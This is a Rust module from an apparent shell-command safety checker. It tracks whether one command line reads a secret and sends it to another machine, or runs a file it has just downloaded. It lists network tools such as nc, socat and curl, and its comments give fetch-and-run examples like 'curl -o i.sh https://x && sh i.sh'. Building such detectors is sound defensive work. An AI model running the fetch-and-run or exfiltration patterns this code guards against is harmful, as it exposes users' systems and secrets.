//! What two commands of one line do together: send a secret away, or run a
//! file that was just downloaded.

use std::cell::{Cell, RefCell};
use std::path::{Path, PathBuf};

use super::super::destructive::extract_mutation_targets;
use super::super::names::{is_script_runner, SHELL_BINS};
use super::super::paths::{resolve_target, PathEnv};

/// Commands that send their arguments or their input to another machine.
const SENDING_BINS: &[&str] = &[
    "aria2c", "curl", "dig", "host", "http", "https", "mail", "mosh", "nc", "ncat", "netcat",
    "nslookup", "rclone", "scp", "sendmail", "sftp", "socat", "ssh", "telnet", "wget",
];

/// Commands whose output nobody has read: downloads and decoded text.
const UNREAD_OUTPUT_BINS: &[&str] = &[
    "curl", "wget", "aria2c", "gh", "base64", "openssl", "xxd", "gunzip",
];

/// What the commands of one pipeline did.
#[derive(Clone, Copy, Default)]
pub(super) struct Facts {
    reads_secret: bool,
    sends: bool,
    /// Text nobody has read goes through the pipeline.
    fetches: bool,
}

/// Facts gathered while the commands of a line are judged one by one.
#[derive(Default)]
pub(super) struct Flows {
    facts: Cell<Facts>,
    downloads: RefCell<Vec<PathBuf>>,
}

impl Flows {
    fn update(&self, change: impl FnOnce(&mut Facts)) {
        let mut facts = self.facts.get();
        change(&mut facts);
        self.facts.set(facts);
    }

    pub(super) fn note_secret(&self) {
        self.update(|facts| facts.reads_secret = true);
    }

    pub(super) fn note_sent(&self) {
        self.update(|facts| facts.sends = true);
    }

    /// Start a pipeline, and return what was gathered before it.
    pub(super) fn enter(&self) -> Facts {
        self.facts.take()
    }

    /// Whether the pipeline, with all it contains, sends a secret away. A
    /// nested one adds what it did to the command that contains it.
    pub(super) fn leave(&self, mut before: Facts, is_nested: bool) -> bool {
        let facts = self.facts.get();
        if is_nested {
            before.reads_secret |= facts.reads_secret;
            before.sends |= facts.sends;
            before.fetches |= facts.fetches;
        }
        self.facts.set(before);
        facts.reads_secret && facts.sends
    }

    /// Record what the command brings to the line.
    pub(super) fn note_command(
        &self,
        exe: &str,
        args: &[String],
        redirects: &[String],
        cwd: &Path,
        env: &PathEnv,
    ) {
        if SENDING_BINS.contains(&exe) {
            self.note_sent();
        }
        if UNREAD_OUTPUT_BINS.contains(&exe) {
            self.update(|facts| facts.fetches = true);
        }
        if !self.facts.get().fetches {
            return;
        }
        // `curl -O https://x/i.sh` names the file after the address.
        let named_by_address = args
            .iter()
            .filter(|arg| matches!(exe, "curl" | "wget") && arg.contains("://"))
            .filter_map(|address| address.split(['?', '#']).next()?.rsplit('/').next())
            .filter(|name| !name.is_empty());
        let written = extract_mutation_targets(exe, args).write;
        let files = written
            .into_iter()
            .chain(redirects.iter().map(String::as_str))
            .chain(named_by_address)
            .filter_map(|file| resolve_target(file, cwd, env).path);
        self.downloads.borrow_mut().extend(files);
    }

    /// `curl -o i.sh https://x && sh i.sh`: nobody has seen the file.
    pub(super) fn runs_a_download(
        &self,
        bin: &str,
        exe: &str,
        args: &[String],
        cwd: &Path,
        env: &PathEnv,
    ) -> bool {
        let downloads = self.downloads.borrow();
        if downloads.is_empty() {
            return false;
        }
        let runs_operand =
            SHELL_BINS.contains(&exe) || is_script_runner(exe) || matches!(exe, "source" | ".");
        let script = args
            .iter()
            .find(|arg| !arg.starts_with('-'))
            .filter(|_| runs_operand);
        let program = Some(bin).filter(|bin| bin.contains('/'));
        program
            .into_iter()
            .chain(script.map(String::as_str))
            .filter_map(|file| resolve_target(file, cwd, env).path)
            .any(|file| downloads.contains(&file))
    }
}
